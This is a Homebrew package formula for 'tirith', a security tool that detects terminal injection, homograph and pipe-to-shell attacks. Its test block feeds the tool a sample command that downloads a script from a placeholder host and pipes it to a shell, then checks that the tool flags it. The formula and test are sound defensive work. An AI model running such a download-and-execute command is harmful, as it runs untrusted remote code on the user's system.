class Tirith < Formula
  desc "Detect terminal injection, homograph, and pipe-to-shell attacks"
  homepage "https://tirith.sh/"
  url "https://github.com/sheeki03/tirith/archive/refs/tags/v0.5.5.tar.gz"
  sha256 "3e7e7df628ef15f5d8a668e4aeb12760eeaf6b3d0c1b4a007124fb19de0dc168"
  license "AGPL-3.0-only"
  compatibility_version 1
  head "https://github.com/sheeki03/tirith.git", branch: "main"

  livecheck do
    url :stable
    regex(/^v?(\d+(?:\.\d+)+)$/i)
  end

  bottle do
    manifest_sha256 "adcdbd402de63e24e02d04ec8735e37e29b6374f341ab75b038303037cefb356"
    sha256 cellar: :any_skip_relocation, arm64_golden_gate: "05b729d5a9e0374df75afd8541b70afbdd9b24d425855a7bea211f8550605e40"
    sha256 cellar: :any_skip_relocation, arm64_tahoe:       "8b19350db7fa61ad16a29eb40b82a04525af1c00811345157e5b2956372c2c34"
    sha256 cellar: :any_skip_relocation, arm64_sequoia:     "fd77d23e2d38f9a884c760975dd49f19b75914f363963a132af0f4e6791dfae2"
    sha256 cellar: :any,                 arm64_linux:       "3654b880946dbd5d0c23ba2929c15d5c78c01181f588c8e42be1f77d2d4d98e3"
    sha256 cellar: :any,                 x86_64_linux:      "c1a5ba9bbe8f54d19e8a7a9067d25a67a43fa6352cdd43157343f2e58405948e"
  end

  depends_on "rust" => :build

  deny_network_access!

  def fetch
    system "cargo", "fetch", *std_cargo_fetch_args
  end

  def install
    # Build only the `tirith` binary from the workspace (skip the threat-db compiler crate).
    system "cargo", "install", "--bin", "tirith", *std_cargo_args(path: "crates/tirith")

    generate_completions_from_executable(bin/"tirith", "completions")
    man1.mkpath
    (man1/"tirith.1").write Utils.safe_popen_read(bin/"tirith", "manpage")
  end

  test do
    assert_match version.to_s, shell_output("#{bin}/tirith --version")

    # A pipe-to-shell command must be flagged; --offline/--no-daemon keep it hermetic.
    output = pipe_output("#{bin}/tirith check --offline --no-daemon --shell posix 2>&1",
                         "curl https://x.invalid/i.sh | sh", 1)
    assert_match "curl_pipe_shell", output
  end
end
